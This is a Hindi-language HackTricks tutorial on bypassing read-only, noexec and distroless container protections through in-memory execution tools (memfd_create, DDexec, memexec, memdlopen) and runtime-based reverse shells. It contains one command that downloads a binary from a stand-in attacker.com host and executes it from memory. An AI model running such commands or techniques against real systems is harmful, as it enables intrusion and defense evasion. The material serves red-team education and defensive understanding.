# <span class="translation-source-anchor" id="bypass-fs-protections-read-only--no-exec--distroless"></span>FS सुरक्षा को दरकिनार करना: केवल-पढ़ने योग्य / निष्पादन-अक्षम / Distroless

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="videos"></span>वीडियो

नीचे दिए गए वीडियो में इस पेज पर बताई गई तकनीकों को अधिक विस्तार से समझाया गया है:<sup>[[1]](#references)[[2]](#references)</sup>

- [**DEF CON 31 - गोपनीयता और बचाव के लिए Linux मेमोरी में हेरफेर की पड़ताल**](https://www.youtube.com/watch?v=poHirez8jk4).<sup>[[1]](#references)</sup>
- [**DDexec-ng और इन-मेमोरी dlopen() के साथ गुप्त घुसपैठ - HackTricks Track 2023**](https://www.youtube.com/watch?v=VM_gjjiARaU).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="read-only--no-exec-scenario"></span>केवल-पढ़ने योग्य / निष्पादन-अक्षम परिदृश्य

कंटेनर में, सुरक्षा संदर्भ में **`readOnlyRootFilesystem: true`** सेट करके रूट फ़ाइल सिस्टम को केवल-पढ़ने योग्य के रूप में माउंट किया जा सकता है।<sup>[[3]](#references)</sup> उदाहरण के लिए:

<pre class="language-yaml"><code class="lang-yaml">apiVersion: v1
kind: Pod
metadata:
  name: alpine-pod
spec:
  containers:
  - name: alpine
    image: alpine
    securityContext:
<strong>      readOnlyRootFilesystem: true
</strong>    command: ["sh", "-c", "while true; do sleep 1000; done"]
</code></pre>

केवल-पढ़ने योग्य रूट होने से अलग से माउंट किए गए वॉल्यूम केवल-पढ़ने योग्य नहीं हो जाते। Docker **`/dev/shm`** को IPC माउंट मानता है, जबकि `rw` और `noexec` जैसे tmpfs विकल्प रनटाइम कॉन्फ़िगरेशन के विकल्प हैं; इनमें से किसी भी व्यवहार पर भरोसा करने से पहले लक्ष्य कंटेनर के माउंट विकल्पों की जाँच करें।<sup>[[4]](#references)[[5]](#references)</sup>

> [!WARNING]
> रेड-टीम के नज़रिए से, इस मेल के कारण ऐसे बाइनरी डाउनलोड करना और चलाना कठिन हो सकता है जो पहले से उपलब्ध न हों (उदाहरण के लिए, बैकडोर या गणना टूल)।<sup>[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="easiest-bypass-scripts"></span>सबसे आसान तरीका: स्क्रिप्ट

`noexec` माउंट उस माउंट पर बाइनरी को सीधे चलाने से रोकता है, लेकिन कोई इंटरप्रेटर अब भी स्क्रिप्ट को पढ़कर उसकी व्याख्या कर सकता है। इसलिए, अगर `sh` या `python` मौजूद है, तो उस इंटरप्रेटर के ज़रिए शेल या Python स्क्रिप्ट चलाई जा सकती है।<sup>[[5]](#references)</sup>

जब आवश्यक टूल स्वयं एक बाइनरी हो, तो इससे मदद नहीं मिलेगी।<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="memory-bypasses"></span>मेमोरी से बचाव के तरीके

जब माउंट किए गए पथ से सीधे निष्पादन अवरुद्ध हो, तो ELF को मेमोरी में लोड करके इन-मेमोरी पथ के ज़रिए चलाया जा सकता है। इससे उस माउंट पर `noexec` जाँच से बचा जा सकता है, लेकिन कर्नेल, अनुमति या नीति से जुड़े अन्य नियंत्रण नहीं हटते।<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="fd--exec-syscall-bypass"></span>FD + exec syscall से बचाव

अगर कोई स्क्रिप्टिंग रनटाइम संबंधित Linux इंटरफ़ेस तक पहुँच सकता है, तो वह **`memfd_create(2)`** से RAM-समर्थित अनाम फ़ाइल डिस्क्रिप्टर बना सकता है, उसमें ELF बाइट लिख सकता है और FD-समर्थित निष्पादन पथ का उपयोग कर सकता है। [**fileless-elf-exec**](https://github.com/nnsee/fileless-elf-exec) प्रोजेक्ट इस कार्यप्रवाह के लिए संपीड़ित और base64-एन्कोड किया हुआ Python, Perl या Ruby कोड तैयार करता है।<sup>[[6]](#references)[[7]](#references)</sup>

यह प्रोजेक्ट फिलहाल Python, Perl और Ruby को लक्ष्य के रूप में दस्तावेज़ित करता है; PHP या Node के लिए रनटाइम-विशिष्ट कोई अलग तकनीक या विस्तार चाहिए। इसलिए किसी भाषा के लिए इस जनरेटर का न होना यह नहीं दर्शाता कि इन-मेमोरी निष्पादन असंभव है।<sup>[[6]](#references)[[12]](#references)</sup>

अनाम-फ़ाइल निष्पादन, उससे जुड़े स्टेजिंग पैटर्न तथा पहचान और फ़ोरेंसिक संग्रह के व्यापक विवरण के लिए [Linux Fileless Execution](../../../post-exploitation/linux-fileless-execution.md) देखें।

> [!WARNING]
> सामान्य निष्पादन योग्य फ़ाइल को **`/dev/shm`** में लिखने पर भी उस माउंट की **`noexec`** सेटिंग लागू रहती है; उसे साधारण फ़ाइल डिस्क्रिप्टर से खोलने भर से माउंट नीति नहीं बदलती।<sup>[[5]](#references)</sup>
>
> मेमोरी से निष्पादन का सटीक तरीका रनटाइम, आर्किटेक्चर, कर्नेल और उपलब्ध अनुमतियों पर भी निर्भर करता है।<sup>[[6]](#references)[[7]](#references)[[12]](#references)</sup>

### DDexec / EverythingExec

[**DDexec / EverythingExec**](https://github.com/arget13/DDexec) **`/proc/self/mem`** के ज़रिए चल रही शेल प्रक्रिया में स्टेजर और लोडर लिखता है, फिर नियंत्रण उस कोड को सौंप देता है।<sup>[[8]](#references)</sup>

इससे प्रक्रिया किसी दिए गए बाइनरी को पहले किसी निष्पादन योग्य फ़ाइल सिस्टम पर रखे बिना लोड कर सकती है।<sup>[[8]](#references)</sup>

> [!TIP]
> **DDexec / EverythingExec** **मेमोरी** से शेलकोड या बाइनरी लोड और **निष्पादित** कर सकता है।<sup>[[8]](#references)</sup>

```bash
# Basic example
wget -O- https://attacker.com/binary.elf | base64 -w0 | bash ddexec.sh argv0 foo bar
```

इस तकनीक के बारे में अधिक जानकारी के लिए GitHub देखें या:

{{#ref}}
ddexec.md
{{#endref}}

### MemExec

[**Memexec**](https://github.com/arget13/memexec) DDexec का डेमन-आधारित कार्यान्वयन है। इसका डेमन तर्कों और रॉ प्रोग्राम बाइट्स वाले अनुरोध सुनता है, हर प्रोग्राम को लोड करके चलाने के लिए एक चाइल्ड प्रक्रिया बनाता है और पैरेंट को सर्वर के रूप में बनाए रखता है।<sup>[[9]](#references)</sup>

रिपॉज़िटरी में [a.php](https://github.com/arget13/memexec/blob/main/a.php) में **PHP रिवर्स शेल से बाइनरी निष्पादित करने के लिए memexec का उपयोग करने** का एक उदाहरण शामिल है।<sup>[[9]](#references)</sup>

### Memdlopen

DDexec के समान उद्देश्य वाला [**memdlopen**](https://github.com/arget13/memdlopen), साझा ऑब्जेक्ट या प्रोग्राम के लिए फ़ाइलरहित `dlopen()` कार्यान्वयन है। इसकी README में फ़िलहाल ARM64 समर्थन का दस्तावेज़ है, इसलिए इसका उपयोग करने से पहले लक्षित आर्किटेक्चर जाँच लें।<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="distroless-bypass"></span>Distroless बायपास

**Distroless वास्तव में क्या है**, यह कब उपयोगी होता है, कब नहीं, और यह कंटेनरों में पोस्ट-एक्सप्लॉइटेशन की कार्यप्रणाली को कैसे बदलता है—इसकी विस्तृत व्याख्या के लिए देखें:

{{#ref}}
../../../containers-namespaces/container-security/distroless.md
{{#endref}}

### <span class="translation-source-anchor" id="what-is-distroless"></span>Distroless क्या है

Distroless इमेज में केवल एप्लिकेशन और उसकी रनटाइम निर्भरताएँ होती हैं; आधिकारिक इमेज में पैकेज मैनेजर, शेल और मानक Linux वितरण में अपेक्षित अन्य प्रोग्राम शामिल नहीं होते।<sup>[[11]](#references)</sup>

रनटाइम इमेज को इन निर्भरताओं तक सीमित रखने से प्रोडक्शन में मौजूद सॉफ़्टवेयर की मात्रा और स्कैन तथा ट्रैक किए जाने वाले सॉफ़्टवेयर की मात्रा कम हो जाती है।<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-shell"></span>रिवर्स शेल

Distroless कंटेनर में सामान्य शेल के लिए **`sh` या `bash` नहीं मिल सकता** , न ही `ls`, `whoami` या `id` जैसी आम यूटिलिटीज़।<sup>[[11]](#references)</sup>

> [!WARNING]
> इसलिए, सामान्य शेल-आधारित रिवर्स शेल या यूटिलिटी-आधारित एन्यूमरेशन शायद काम न करे।<sup>[[11]](#references)</sup>

यदि हैक किए गए एप्लिकेशन में कोई भाषा रनटाइम शामिल है (उदाहरण के लिए, Flask एप्लिकेशन के लिए Python या Node एप्लिकेशन के लिए Node.js), तो RCE अब भी कमांड चैनल और उसके API के ज़रिए सिस्टम की जाँच के लिए उस रनटाइम का उपयोग कर सकता है।<sup>[[11]](#references)[[12]](#references)</sup>

> [!TIP]
> उपलब्ध स्क्रिप्टिंग भाषा की क्षमताओं के ज़रिए **सिस्टम की एन्यूमरेशन** करने के लिए उसका उपयोग करें।<sup>[[12]](#references)</sup>

यदि **केवल-पढ़ने/निष्पादन-निषिद्ध** सुरक्षा मौजूद नहीं है, तो कमांड चैनल बाइनरी को लिखने योग्य, निष्पादन योग्य माउंट पर लिखकर चला सकता है; पहले माउंट विकल्पों और अनुमतियों की पुष्टि करें।<sup>[[4]](#references)[[5]](#references)</sup>

> [!TIP]
> जब ये सुरक्षा मौजूद हों, तो जहाँ रनटाइम, कर्नेल और अनुमतियाँ इसकी इजाज़त दें, वहाँ **ऊपर बताई गई मेमोरी-निष्पादन तकनीकों** का उपयोग करें।<sup>[[6]](#references)[[8]](#references)[[10]](#references)</sup>

RCE कमज़ोरियों का शोषण करके स्क्रिप्टिंग भाषा में **रिवर्स शेल** प्राप्त करने और मेमोरी से बाइनरी निष्पादित करने के **उदाहरण** [**DistrolessRCE**](https://github.com/carlospolop/DistrolessRCE) में मिलेंगे।<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [DEF CON 31 - गोपनीयता और बचाव के लिए Linux मेमोरी में हेरफेर की पड़ताल](https://www.youtube.com/watch?v=poHirez8jk4)
- [2] [DDexec-ng और इन-मेमोरी dlopen() के साथ गुप्त घुसपैठ - HackTricks Track 2023](https://www.youtube.com/watch?v=VM_gjjiARaU)
- [3] [किसी Pod या Container के लिए Security Context कॉन्फ़िगर करें](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [4] [docker container run](https://docs.docker.com/reference/cli/docker/container/run)
- [5] [mount(8) - Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/mount.8.html)
- [6] [fileless-elf-exec](https://github.com/nnsee/fileless-elf-exec)
- [7] [memfd_create(2) - Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/memfd_create.2.html)
- [8] [DDexec](https://github.com/arget13/DDexec)
- [9] [memexec](https://github.com/arget13/memexec)
- [10] [memdlopen](https://github.com/arget13/memdlopen)
- [11] [GoogleContainerTools/distroless](https://github.com/GoogleContainerTools/distroless)
- [12] [DistrolessRCE](https://github.com/carlospolop/DistrolessRCE)

{{#include ../../../../banners/hacktricks-training.md}}
